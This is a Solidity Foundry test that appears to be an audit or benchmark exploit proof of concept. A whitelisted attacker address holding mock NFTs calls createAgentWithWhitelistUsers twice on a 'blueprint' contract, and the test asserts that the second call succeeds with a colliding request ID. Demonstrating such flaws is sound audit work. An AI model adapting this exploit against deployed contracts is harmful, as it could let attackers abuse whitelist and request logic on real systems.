// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L10_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private constant ATTACKER = address(0xB0B);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 1);
        nft.mint(ATTACKER, 2);
        blueprint.addWhitelistAddress(ATTACKER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "proposal";
        string memory url = "url";

        vm.startPrank(ATTACKER);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), url, 1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), "url2", 2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {}
        vm.stopPrank();

        assertTrue(secondOk, "second whitelisted create reverted");
        assertEq(req1, req2, "request IDs did not collide");
    }
}
